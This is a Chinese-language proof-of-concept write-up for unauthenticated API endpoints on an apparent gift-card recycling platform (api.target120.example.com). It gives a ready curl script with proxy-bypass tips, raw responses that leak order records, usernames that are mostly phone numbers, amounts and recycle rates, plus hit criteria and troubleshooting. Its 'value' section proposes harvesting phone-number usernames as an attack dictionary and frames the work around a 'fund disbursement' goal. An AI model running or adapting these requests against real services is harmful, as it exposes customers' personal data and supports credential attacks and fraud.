# api.target120.example.com 匿名数据面接口（POC）

## 一、原理与前提
平台为 PHP（ThinkPHP）自研，路由 `/api/<Controller>/<action>`。**独立 API 登录域** `api.target120.example.com`
（与 web 运营域分开）上，`index` 与 `goods` 两个控制器的方法未挂鉴权中间件，匿名（无 Cookie / 无 Token）即返业务 JSON。

前提：
- 无需任何账号 / Cookie / Authorization；
- 若本机 DNS 被 fake-ip / 代理劫持导致拿到 SPA 外壳或 502，需 `--noproxy '*'` 并 `--resolve` 直连源站 IP；
- 仅做 **只读** 探测：不要调用 createOrder / submitCard / withdraw 等写或资金类路径。

## 二、复现脚本（bash + curl）
```bash
DOMAIN=api.target120.example.com
C="curl -sS --noproxy '*' --max-time 15 -H 'User-Agent: Mozilla/5.0' -H 'Accept: application/json'"

# 1) 随机 20 条真实订单业绩（id/username/卡种/成交金额/成交时间/type），多次请求会轮换
for i in 1 2 3; do $C "https://$DOMAIN/api/index/getRandomList"; echo; done

# 2) 全量回收卡种目录 + 逐面值回收折扣（faceValue / recycleRate / customRate）
$C "https://$DOMAIN/api/goods/getGoodsList"

# 3) 商品详情 / 推荐 / 分类（均匿名）
$C "https://$DOMAIN/api/goods/getGoodsDetail?id=130"
$C "https://$DOMAIN/api/goods/recommend"
$C "https://$DOMAIN/api/goods/getCategoryList"

# 4) 运营主体协议（匿名泄露公司主体）
$C "https://$DOMAIN/api/index/getAgreement"

# 对照组（应 401，用来证明鉴权层存在）
$C "https://$DOMAIN/api/user/getUserInfo"
$C "https://$DOMAIN/api/order/createOrder"
$C "https://$DOMAIN/api/Workbench/overview"
$C "https://$DOMAIN/api/user/login"
```

原始请求/响应：
```http
GET /api/index/getRandomList HTTP/1.1
Host: api.target120.example.com
Accept: application/json

HTTP/1.1 200 OK
{"code":200,"message":"随机获取20条订单记录！","data":[
 {"id":3040,"username":"Jingyu","add_time":"2026-03-19 21:28:15","name":"京东E卡","money":"500.00","type":1},
 {"id":3048,"username":"13800138000","add_time":"2026-03-20 20:11:38","name":"京东E卡(鱼期乐套装)","money":"1000.00","type":1}
]}
```
```http
GET /api/goods/getGoodsList HTTP/1.1
Host: api.target120.example.com

HTTP/1.1 200 OK
{"code":200,"message":"商品列表","data":[
 {"id":130,"cardProductId":65972,"title":"中石化加油券包","status":0,
 "faceValueList":[{"faceValue":1000,"recycleRate":"0.945","customRate":"0.935"}]}
]}
```
```http
GET /api/user/getUserInfo HTTP/1.1
Host: api.target120.example.com

HTTP/1.1 401 Unauthorized
{"code":401,"message":"请先授权登录","errCode":40301}
```

## 三、命中判据
1. `/api/index/getRandomList` 返回 `code=200` 且 `data` 为 20 条含 `username / name / money / add_time` 的记录；
2. `/api/goods/getGoodsList` 返回 `code=200` 且 `data[].faceValueList[]` 含 `recycleRate`（逐面值回收折扣）；
3. **对照组必须成立**：`/api/user/getUserInfo`、`/api/order/createOrder`、`/api/Workbench/overview`
 全部 `401 {"code":401,"message":"请先授权登录","errCode":40301}` → 证明是定向漏挂、非全站裸奔；
4. **反缓存**：多次刷新 `getRandomList`，`data` 首条 id/时间应轮换 → 真实动态数据，排除 CDN 缓存伪造 200。

## 四、实测结果（2026-11-10， / finding 407）
- `index/getRandomList`：200，20 条真实订单，username 多为手机号、卡种含"京东E卡"/"京东E卡(鱼期乐套装)"/"苹果充值卡"、金额 100–1000；
- `goods/getGoodsList`：200，全量卡种目录（如"中石化加油券包" faceValue 1000 recycleRate 0.945），`update_time` 2026-10 坐实在营；
- `goods/getGoodsDetail|recommend|getCategoryList`：均 200；
- `index/getAgreement`：200，泄露运营主体；
- 对照组 user/order/Workbench：全部 401 errCode 40301；`user/login`：400 "验证码ID必须填写"。

## 五、价值与边界
- **可用于**：确认平台真实在营与规模、拿卡种/折扣数据源、收集手机号类用户名做字典、拿订单样本做资金对账基准；
- **不能用于**：本组接口没有卡号验真 oracle，下单/提现/卡号提交面全在 token 之后 —— 对"资金下发"目标零产出，**不要把它误判为资金链路突破**。

## 六、失败排查
- 返回 HTML / SPA 外壳 → 走了代理或 Host/SNI 不符，`--noproxy '*'` + `--resolve` 直连；
- `404` → 该实例前缀不同，试 `/index.php/api/index/getRandomList` 或 `?c=Index&a=getRandomList` 风格；
- `data: []` → 补分页/分类参数；
- 全站都 200 同体 → 判为拦截层伪造，不成立。
